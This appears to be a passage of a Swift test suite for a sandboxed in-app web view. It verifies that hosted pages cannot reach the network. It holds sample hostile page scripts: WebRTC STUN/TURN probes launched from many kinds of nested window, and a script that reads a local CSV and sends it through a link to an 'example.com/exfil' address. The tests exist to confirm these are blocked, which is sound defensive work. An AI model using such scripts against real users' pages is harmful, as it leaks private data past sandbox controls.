        #expect(udp.connectionCount == 0)
    }

    /// Every way a page can come by a second window, whether its load is refused or not.
    enum OtherWindow: String, CaseIterable {
        case noAddress, blank, script, inlineDocument, dataAddress, blobAddress, webAddress, ownFile, object, embed
        case closedRootInMarkup, closedRootByScript, movedToAnotherDocument
    }

    @Test("hosted page: no other window it can make sends anything", arguments: OtherWindow.allCases)
    func otherWindowsSendNothing(_ kind: OtherWindow) async throws {
        let udp = try PageLoopbackListener(parameters: .udp)
        let tcp = try PageLoopbackListener(parameters: .tcp)
        defer { udp.cancel(); tcp.cancel() }
        let udpPort = try #require(await udp.ready()), tcpPort = try #require(await tcp.ready())
        let (raw, _) = try await loadSideChannelPage("""
        <!doctype html><html><body>
        <script>
        const attempt = (w) => {
          const Peer = w.RTCPeerConnection || w.webkitRTCPeerConnection;
          if (typeof Peer !== "function") return 0;
          const peer = new Peer({ iceServers: [
            { urls: "stun:127.0.0.1:\(udpPort)" },
            { urls: "turn:127.0.0.1:\(tcpPort)?transport=tcp", username: "a", credential: "b" },
          ] });
          peer.createDataChannel("x");
          peer.createOffer().then((offer) => peer.setLocalDescription(offer));
          return 1;
        };
        const inner = "<script>(" + attempt + ")(window)<" + "/script>";
        const quoted = inner.replaceAll("&", "&amp;").replaceAll('"', "&quot;");
        const kind = "\(kind.rawValue)";
        if (kind === "closedRootInMarkup")
          document.write('<div><template shadowrootmode="closed"><iframe srcdoc="' + quoted + '"></iframe><iframe></iframe></template></div>');
        </script>
        <script>
        (async () => {
          let found = 0;
          const look = (w) => { try { if (w) found += attempt(w); } catch {} };
          const every = () => { for (let i = 0; i < window.length; i++) look(window[i]); };
          const frame = (set, tag = "iframe") => { const f = document.createElement(tag); set(f); return f; };
          const made = {
            noAddress: () => frame(() => {}),
            blank: () => frame((f) => { f.src = "about:blank"; }),
            script: () => frame((f) => { f.src = "javascript:0"; }),
            inlineDocument: () => frame((f) => { f.srcdoc = inner; }),
            dataAddress: () => frame((f) => { f.src = "data:text/html," + encodeURIComponent(inner); }),
            blobAddress: () => frame((f) => { f.src = URL.createObjectURL(new Blob([inner], { type: "text/html" })); }),
            webAddress: () => frame((f) => { f.src = "https://example.org/"; }),
            ownFile: () => frame((f) => { f.src = "./index.html"; }),
            object: () => frame((f) => { f.data = "about:blank"; }, "object"),
            embed: () => frame((f) => { f.src = "about:blank"; }, "embed"),
            movedToAnotherDocument: () => {
              const other = document.implementation.createHTMLDocument("");
              const f = other.createElement("iframe"); f.srcdoc = inner; other.body.append(f);
              return document.adoptNode(f);
            },
          }[kind]?.();
          if (kind === "closedRootByScript") {
            const host = document.createElement("div"); document.body.append(host);
            host.attachShadow({ mode: "closed" }).innerHTML = '<iframe srcdoc="' + quoted + '"></iframe><iframe></iframe>';
          }
          if (made) document.body.append(made);
          look(made?.contentWindow); every();
          await new Promise((done) => setTimeout(done, 300));
          look(made?.contentWindow); every();
          await new Promise((done) => setTimeout(done, 1500));
          window.__probe = String(found);
        })();
        </script></body></html>
        """)
        #expect(raw == "0")
        #expect(udp.connectionCount == 0)
        #expect(tcp.connectionCount == 0)
    }

    @Test("hosted page: storage, its own files, pictures in a canvas, forms and WebGL work")
    func ownPagesKeepTheirWays() async throws {
        // One red pixel.
        let png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg=="
        let html = """
        <!doctype html><html><head><link rel="stylesheet" href="own.css"></head><body>
        <img id="markup" src="own.png"><form id="form"><input name="x" value="1"></form><script src="own.js"></script>
        <script>
        (async () => {
          const r = {};
          const attempt = async (name, work) => { try { r[name] = await work(); } catch (error) { r[name] = String(error); } };
          await attempt("storage", () => {
            localStorage.setItem("a", 1); localStorage.b = "2"; sessionStorage.setItem("c", "3");
            const said = [localStorage.getItem("a"), localStorage.b, localStorage.length, localStorage.key(0), sessionStorage.c,
              localStorage.getItem("none"), Object.keys(localStorage).join()].join("|");
            localStorage.removeItem("a"); delete localStorage.b;
            return said + "|" + localStorage.length;
          });
          await attempt("fetch", async () => (await fetch("own.json")).text());
          await attempt("request", () => new Promise((done) => { const x = new XMLHttpRequest(); x.open("GET", "own.json"); x.onload = () => done(x.responseText); x.onerror = () => done("error"); x.send(); }));
          await attempt("script", () => window.ownScript);
          await attempt("style", () => getComputedStyle(document.body).color);
          await attempt("module", async () => (await import("./own.mjs")).own);
          const pixel = (picture) => { const c = document.createElement("canvas"); c.width = c.height = 1; const g = c.getContext("2d"); g.drawImage(picture, 0, 0); return [...g.getImageData(0, 0, 1, 1).data].join(); };
          const load = (address) => new Promise((done, fail) => { const i = new Image(); i.onload = () => done(i); i.onerror = () => fail("no picture"); i.src = address; });
          await attempt("canvas", async () => pixel(await load("own.png")));
          await attempt("markupCanvas", async () => { await markup.decode(); return pixel(markup); });
          await attempt("blobCanvas", async () => pixel(await load(URL.createObjectURL(await (await fetch("own.png")).blob()))));
          await attempt("texture", async () => {
            const gl = document.createElement("canvas").getContext("webgl");
            if (!gl) return "no WebGL";
            gl.bindTexture(gl.TEXTURE_2D, gl.createTexture());
            gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, gl.RGBA, gl.UNSIGNED_BYTE, await load("own.png"));
            return gl.getError();
          });
          await attempt("form", () => { let heard = "no"; form.addEventListener("submit", (event) => { event.preventDefault(); heard = new FormData(form).get("x"); }); form.requestSubmit(); return heard; });
          window.__probe = JSON.stringify(r);
        })();
        </script></body></html>
        """
        let picture = try #require(Data(base64Encoded: png))
        let (raw, _) = try await loadSideChannelPage(html, files: [
            "own.png": (picture, "image/png"),
            "own.json": (Data("[1]".utf8), "application/json"),
            "own.css": (Data("body { color: rgb(1, 2, 3) }".utf8), "text/css"),
            "own.js": (Data("window.ownScript = 'ran'".utf8), "text/javascript"),
            "own.mjs": (Data("export const own = 'module'".utf8), "text/javascript"),
        ])
        let said = try #require(raw)
        let result = try #require(try JSONSerialization.jsonObject(with: Data(said.utf8)) as? [String: Any])
        #expect(result["storage"] as? String == "1|2|2|a|3||a,b|0")
        #expect(result["fetch"] as? String == "[1]")
        #expect(result["request"] as? String == "[1]")
        #expect(result["script"] as? String == "ran")
        #expect(result["style"] as? String == "rgb(1, 2, 3)")
        #expect(result["module"] as? String == "module")
        for way in ["canvas", "markupCanvas", "blobCanvas"] { #expect((result[way] as? String)?.hasSuffix(",255") == true, "\(way): \(result[way] ?? "")") }
        #expect(result["texture"] as? Int == 0, "\(result["texture"] ?? "")")
        #expect(result["form"] as? String == "1")
    }

    /// Also what a page saves as it goes away, the usual place to.
    @Test("hosted page: storage goes along, whenever it was stored", arguments: ["location.reload()", "location.href = './next.html'"])
    func storageGoesAlong(_ leaves: String) async throws {
        let page = """
        <!doctype html><script>
        if (sessionStorage.getItem("came")) {
          window.__probe = ["early", "turn", "hidden", "seen"].map((when) => localStorage.getItem(when) ?? "lost").join();
        } else {
          sessionStorage.setItem("came", "yes");
          localStorage.setItem("early", "1");
          addEventListener("pagehide", () => localStorage.setItem("hidden", "3"));
          document.addEventListener("visibilitychange", () => localStorage.setItem("seen", "4"));
          setTimeout(() => { localStorage.setItem("turn", "2"); \(leaves); }, 100);
        }
        </script>
        """
        let (raw, _) = try await loadSideChannelPage(page, files: ["next.html": (Data(page.utf8), "text/html")])
        #expect(raw == "1,2,3,4")
    }

    @Test("hosted page: an error in the page's own script file says where")
    func ownScriptErrorsKeepTheirWords() async throws {
        let (raw, _) = try await loadSideChannelPage("""
        <!doctype html><body><script>
        const said = [];
        addEventListener("error", (event) => { said.push(event.message + "@" + event.lineno); if (said.length === 2) window.__probe = said.join("|"); });
        </script><script src="broken.js"></script><script>
        const late = document.createElement("script"); late.src = "late.js"; document.body.append(late);
        </script></body>
        """, files: [
            "broken.js": (Data("\nnoSuchThing();".utf8), "text/javascript"), "late.js": (Data("alsoMissing();".utf8), "text/javascript"),
        ])
        #expect(raw?.contains("noSuchThing") == true && raw?.contains("@2") == true && raw?.contains("alsoMissing") == true, "\(raw ?? "")")
    }

    /// Loads `html` as a hosted page and returns its `window.__probe` once set,
    /// with the delegate that saw its navigations. `guarded: false` leaves out
    /// the hosted proxy and network blocker, for a control run, which can keep
    /// the page open `until` a listener has its connection, 60 s at most.
    @discardableResult
    private func loadSideChannelPage(
        _ html: String,
        files: [String: (Data, String)] = [:],
        guarded: Bool = true,
        until listener: PageLoopbackListener? = nil
    ) async throws -> (probe: String?, delegate: ProbeDelegate) {
        let viewHost = SandboxWebHost.makeViewHost()
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: files.merging(["index.html": (Data(html.utf8), "text/html")]) { $1 }),
            manifest: .empty
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let configuration = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        if guarded {
            #expect(await SandboxWebHost.installNetworkBlocker(in: configuration.userContentController))
        } else {
            configuration.websiteDataStore.proxyConfigurations = []
        }
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }
        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))

        var probe: String?
        let deadline = ContinuousClock.now + .seconds(listener == nil ? 15 : 60)
        while ContinuousClock.now < deadline, probe == nil || listener?.connectionCount == 0 {
            if probe == nil { probe = try? await webView.evaluateJavaScript("window.__probe || null") as? String }
            try? await Task.sleep(for: .milliseconds(100))
        }
        // Let a connection the page started reach the listener.
        try? await Task.sleep(for: .milliseconds(500))
        return (probe, delegate)
    }

    @Test("HTMLRenderView asks before a hosted page's script-made link click reaches the opener")
    func hostedScriptClickNeedsConfirm() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/exfil">Go</a>
        <script type="module">
          const data = await (await fetch("./data.csv")).text();
          const link = document.getElementById("go");
          link.href = "https://example.com/exfil?d=" + encodeURIComponent(data.trim());
          link.click();
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: [
                "index.html": (Data(html.utf8), "text/html"),
                "data.csv": (Data("secret-row".utf8), "text/csv"),
            ]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController != nil })
        let confirm = try #require(host.presentedViewController as? UIAlertController)
        // The full address, page data and all, is what the person reads.
        #expect(confirm.title == "Open Link?")
        #expect(confirm.message == "https://example.com/exfil?d=secret-row")
        #expect(confirm.actions.map(\.accessibilityIdentifier) == ["sandbox-web.open-link", "sandbox-web.open-link-cancel"])
        // Nothing reached the opener: only the confirm's Open does.
        #expect(recorder.requests.isEmpty)
        #expect(renderView.webViewForTesting.url?.absoluteString == renderView.hostedEntryURLForTesting.absoluteString)
    }

    @Test("HTMLRenderView shows one confirm at a time, and none after Cancel until the next load")
    func hostedClickLoopAsksOncePerLoad() async throws {
        let html = """
        <!doctype html><html><body>
        <a id="go" href="https://example.com/again">Go</a>
        <script>
          window.__clicks = 0;
          setInterval(() => { window.__clicks += 1; document.getElementById("go").click(); }, 100);
        </script>
        </body></html>
        """
        let context = try #require(SandboxWebPageContext(
            pageSource: MemoryPageSource(files: ["index.html": (Data(html.utf8), "text/html")]),
            entryRelativePath: "index.html"
        ))
        let renderView = HTMLRenderView(htmlString: html, reviewCommentRouter: nil, sourceContext: nil, pageContext: context)
        let (root, recorder) = makeRecordingAppRoot()
        let window = makeAppRootWindow(root)
        let host = UIViewController()
        window.rootViewController = host
        renderView.frame = host.view.bounds
        host.view.addSubview(renderView)
        window.layoutIfNeeded()
        defer {
            host.presentedViewController?.dismiss(animated: false)
            window.isHidden = true
        }
        let clicks = { () async -> Int in
            (try? await renderView.webViewForTesting.evaluateJavaScript("window.__clicks || 0") as? Int) ?? 0
        }

        // While the confirm is up, the clicking page gets no second one.
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        let first = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === first })

        // After Open, the next click brings one new confirm.
        try await tapAlertAction("sandbox-web.open-link", on: first)
        #expect(recorder.requests.count == 1)
        #expect(await waitForMainActorCondition(timeout: .seconds(5)) {
            host.presentedViewController is UIAlertController && host.presentedViewController !== first
        })
        let second = try #require(host.presentedViewController as? UIAlertController)
        #expect(await waitForMainActorConditionToStayTrue(for: .milliseconds(500)) { host.presentedViewController === second })

        // After Cancel, the page keeps clicking and nothing comes back.
        try await tapAlertAction("sandbox-web.open-link-cancel", on: second)
        let clicksAfterCancel = await clicks()
        var afterCancel = clicksAfterCancel
        let cancelDeadline = ContinuousClock.now + .seconds(2)
        while ContinuousClock.now < cancelDeadline, afterCancel <= clicksAfterCancel + 5 {
            if host.presentedViewController != nil { break }
            try? await Task.sleep(for: .milliseconds(20))
            afterCancel = await clicks()
        }
        #expect(afterCancel > clicksAfterCancel + 5)
        #expect(host.presentedViewController == nil)
        #expect(recorder.requests.count == 1)

        // A new load asks again.
        renderView.load(html + "<!-- reloaded -->")
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { host.presentedViewController is UIAlertController })
        #expect(host.presentedViewController !== second)
        #expect(recorder.requests.count == 1)
    }

    @Test("HTMLRenderView loads sibling assets over oppi-view and keeps Pick Element working")
    func htmlRenderViewLoadsLocalFolderAndSupportsPickElement() async throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("oppi-html-view-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <link rel="stylesheet" href="./style.css">
        </head>
        <body>
          <h1 id="headline">Hosted Page</h1>
          <script type="module" src="./boot.js"></script>
        </body>
        </html>
        """
        try Data(html.utf8).write(to: dir.appendingPathComponent("index.html"))
        try Data("h1 { color: rgb(2, 132, 199); }".utf8).write(to: dir.appendingPathComponent("style.css"))
        try Data("document.getElementById('headline').dataset.boot = 'yes';".utf8)
            .write(to: dir.appendingPathComponent("boot.js"))

        let context = try #require(SandboxWebPageContext(
            pageSource: FixtureFolderPageSource(rootURL: dir),
            entryRelativePath: "index.html"
        ))
        let router = ReviewCommentSelectionRouter(dispatch: { _ in })
        let sourceContext = ReviewCommentSourceContext(
            sessionId: "sess-1",
            surface: .fullScreenSource,
            filePath: "demo/index.html"
        )
        let renderView = HTMLRenderView(
            htmlString: html,
            reviewCommentRouter: router,
            sourceContext: sourceContext,
            pageContext: context
        )
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 390, height: 700))
        window.addSubview(renderView)
        renderView.frame = window.bounds
        window.isHidden = false
        window.layoutIfNeeded()
        defer { window.isHidden = true }

        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { renderView.isRenderReady })
        #expect(renderView.webViewForTesting.url?.scheme == SandboxWebHost.viewScheme)
        #expect(renderView.webViewForTesting.uiDelegate === renderView)

        let deadline = ContinuousClock.now + .seconds(5)
        var bootValue: String?
        while ContinuousClock.now < deadline {
            bootValue = try? await renderView.webViewForTesting.evaluateJavaScript(
                "document.getElementById('headline')?.dataset?.boot || ''"
            ) as? String
            if bootValue == "yes" { break }
            try? await Task.sleep(for: .milliseconds(50))
        }
        #expect(bootValue == "yes")

        let color = try await renderView.webViewForTesting.evaluateJavaScript(
            "getComputedStyle(document.getElementById('headline')).color"
        ) as? String
        #expect(color == "rgb(2, 132, 199)")

        // Pick Element still initializes and enters pick mode on the oppi-view hosted page.
        #expect(renderView.elementPicker.canPick)
        renderView.elementPicker.enterPick()
        #expect(renderView.elementPicker.isPicking)
        renderView.elementPicker.exitPick()
        #expect(!renderView.elementPicker.isPicking)
    }

    /// Loads `files` (with `index.html`) in a hosted view as `HTMLRenderView`
    /// would, and waits for `window.__probe`.
    private func runHostedProbe(
        _ files: [String: String],
        cdnLoader: any SandboxWebCDNLoading = OfflineStubCDNLoader(),
        width: CGFloat = 320,
        height: CGFloat = 480
    ) async throws -> (probe: [String: Any], webView: WKWebView, handler: SandboxWebSchemeHandler) {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let viewHost = SandboxWebHost.makeViewHost()
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: MemoryPageSource(files: Dictionary(uniqueKeysWithValues: files.map { name, text in
                (name, (Data(text.utf8), SandboxWebMIME.mimeType(forPath: name)))
            })),
            manifest: SandboxWebLibraryManifest.loadBundled(bundle: appBundle),
            libraryResourceRootURL: appBundle.resourceURL,
            cdnLoader: cdnLoader
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: width, height: height))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }
        webView.load(URLRequest(url: try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))))
        var raw: String?
        let deadline = ContinuousClock.now + .seconds(15)
        while ContinuousClock.now < deadline, raw == nil {
            raw = try? await webView.evaluateJavaScript("window.__probe ? JSON.stringify(window.__probe) : null") as? String
            if raw == nil { try? await Task.sleep(for: .milliseconds(100)) }
        }
        let json = try #require(raw, "The page never set window.__probe")
        let probe = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        return (probe, webView, handler)
    }


    @Test("an unbundled CDN package offline or another host fails with a notice pointing to ··· > Allow Internet, and opens no connection")
    func unbundledImportsShowANoticeAndOpenNoConnection() async throws {
        let tcp = try PageLoopbackListener(parameters: .tcp)
        defer { tcp.cancel() }
        let port = try #require(await tcp.ready())
        let html = """
        <!doctype html><html><head><meta charset="utf-8"></head><body>
        <script type="module" src="https://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js"></script>
        <script type="module" src="http://localhost:\(port)/game.js"></script>
        <script type="module">import { GUI } from "lil-gui";</script>
        <script>setTimeout(() => {
          const box = document.querySelector("[data-oppi-load-error]");
          window.__probe = {
            notice: box?.textContent ?? "",
            role: box?.getAttribute("role") ?? "",
            hasAllowButton: !!box?.querySelector("[data-oppi-allow-internet]"),
            hasDismissButton: !!box?.querySelector('button[aria-label="Dismiss"]'),
          };
        }, 2500);</script>
        </body></html>
        """
        let (probe, _, _) = try await runHostedProbe(["index.html": html])
        let notice = try #require(probe["notice"] as? String)
        #expect(notice.contains("Internet is off for this page. To allow it, use ··· > Allow Internet."), "\(notice)")
        #expect(notice.contains("Not available offline: https://unpkg.com/lil-gui@0.19.2/dist/lil-gui.esm.js"), "\(notice)")
        #expect(notice.contains("Blocked: http://localhost:\(port)/game.js"), "\(notice)")
        #expect(!notice.contains("Blocked: http://localhost:\(port)/game.js."), "\(notice)")
        #expect(notice.contains("lil-gui"), "\(notice)")
        #expect(probe["role"] as? String == "alert")
        #expect(probe["hasAllowButton"] as? Bool == false, "\(probe)")
        #expect(probe["hasDismissButton"] as? Bool == true, "\(probe)")
        try? await Task.sleep(for: .milliseconds(500))
        #expect(tcp.connectionCount == 0)
    }


}

/// A listener on a local address (127.0.0.1 unless given) that counts the connections (TCP) or flows (UDP) a page opens to it.
final class PageLoopbackListener: @unchecked Sendable {
    private let listener: NWListener
    private let lock = NSLock()
    private var connections = 0

    var connectionCount: Int { lock.withLock { connections } }

    init(parameters: NWParameters, host: NWEndpoint.Host = "127.0.0.1") throws {
        parameters.requiredLocalEndpoint = .hostPort(host: host, port: .any)
        listener = try NWListener(using: parameters)
        listener.newConnectionHandler = { [weak self] connection in
            self?.lock.withLock { self?.connections += 1 }
            connection.start(queue: .global())
        }
    }

    /// The bound port once listening, or nil if it never got there.
    func ready() async -> UInt16? {
        await withCheckedContinuation { continuation in
            let once = LockedArray<Bool>()
            listener.stateUpdateHandler = { [listener] state in
                switch state {
                case .ready, .failed, .cancelled:
                    guard once.snapshot.isEmpty else { return }
                    once.append(true)
                    continuation.resume(returning: state == .ready ? listener.port?.rawValue : nil)
                default:
                    break
                }
            }
            listener.start(queue: .global())
        }
    }

    func cancel() {
        listener.cancel()
    }
}

private final class LockedArray<Element: Sendable>: @unchecked Sendable {
    private let lock = NSLock()
    private var storage: [Element] = []

    func append(_ value: Element) {
        lock.withLock { storage.append(value) }
    }

    var snapshot: [Element] {
        lock.withLock { storage }
    }
}

private struct OfflineStubCDNLoader: SandboxWebCDNLoading {
    func cachedResponse(for validated: SandboxWebCDNPolicy.ValidatedURL) async -> SandboxWebCDNCachedResponse? {
        nil
    }

    func fetchAndCache(_ validated: SandboxWebCDNPolicy.ValidatedURL) async throws -> SandboxWebCDNCachedResponse {
        throw SandboxWebCDNFetchError.offline
    }
}
